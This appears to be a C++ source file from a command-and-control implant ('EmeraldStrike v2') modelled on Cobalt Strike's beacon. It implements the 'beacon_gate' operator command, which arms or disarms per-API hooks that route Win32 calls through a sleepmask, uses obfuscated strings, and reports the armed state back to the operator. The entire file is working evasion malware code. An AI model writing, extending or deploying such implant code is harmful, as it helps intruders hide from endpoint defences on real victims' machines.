// EmeraldStrike v2 — beacon_gate command (src/commands/cmd_beacon_gate.cc,
// P3 W-D4 toggle, P4-C arming)
//
// CS semantics (user guide, Housekeeping/beacon_gate):
//   beacon_gate [disable|enable]
// "Change the use of beacon_gate at runtime to disable/enable the
//  functionality."
//
// P4-C arming: 'enable' flips bBeaconGateEnabled via the engine's
// beacon_gate_enable() and ARMS the hooks — the per-API gate_ wrappers in
// evasion/beacon_gate.cc become live the moment the flag is set AND the
// sleepmask is loaded (pfnSleepMask + bSleepMaskLoaded: the gate routes
// Win32 calls through the sleepmask's FUNCTION_CALL dispatch). The response
// reports the armed state so the operator can see whether hooks are live.

#include "config.h"
#ifdef INCLUDE_CMD_BEACON_GATE

#include "commands.h"
#include "common.h"
#include "evasion/beacon_gate_impl.h"
#include "evasion/sleepmask.h"

VOID cmd_beacon_gate(PINSTANCE inst, PPARSER args, PPACKAGE response) {
    DWORD action_len = 0;
    char* action = parser_string(args, &action_len);

    xstr(_en, "enable");
    xstr(_dis, "disable");

    if (action && action_len >= 2 && action[0] == 'e') {
        // starts with 'e' -> enable (arm)
        beacon_gate_enable(inst);
#if SLEEP_MASK_TYPE == MASK_UDRL
        // arm deterministically: force the sleepmask COFF load now instead
        // of waiting for the next do_sleep (ms=0 -> mask no-op wait)
        if (!inst->pfnSleepMask || !inst->bSleepMaskLoaded)
            sleep_mask_udrl(inst, 0);
#endif
        if (inst->pfnSleepMask && inst->bSleepMaskLoaded) {
            package_add_string(inst, response, XSTR("beacon_gate enabled - hooks armed"));
        } else {
#if SLEEP_MASK_TYPE == MASK_UDRL
            char eb[96] = {0};
            char* ep = eb;
            {
                const char* m = XSTR("beacon_gate enabled - sleepmask load failed step ");
                while (*m) *ep++ = *m++;
                DWORD v = inst->dwSleepMaskFailStep;
                if (!v) { *ep++ = '0'; }
                else { char t[12]; int ti = 0; while (v) { t[ti++] = (char)('0' + v % 10); v /= 10; }
                       while (ti) *ep++ = t[--ti]; }
            }
            package_add_string(inst, response, eb);
#else
            package_add_string(inst, response,
                XSTR("beacon_gate enabled - no sleepmask (build mask engine is not udrl), hooks not armed"));
#endif
        }
    } else if (action && action_len >= 2 && action[0] == 'd') {
        beacon_gate_disable(inst);
        package_add_string(inst, response, XSTR("beacon_gate disabled - hooks disarmed"));
    } else {
        // no/unknown action: status echo (armed = flag set + sleepmask loaded)
        if (inst->bBeaconGateEnabled && inst->pfnSleepMask && inst->bSleepMaskLoaded) {
            package_add_string(inst, response, XSTR("beacon_gate is enabled - hooks armed"));
        } else if (inst->bBeaconGateEnabled) {
            package_add_string(inst, response,
                XSTR("beacon_gate is enabled - no sleepmask loaded, hooks not armed"));
        } else {
            package_add_string(inst, response, XSTR("beacon_gate is disabled"));
        }
    }
}

#endif
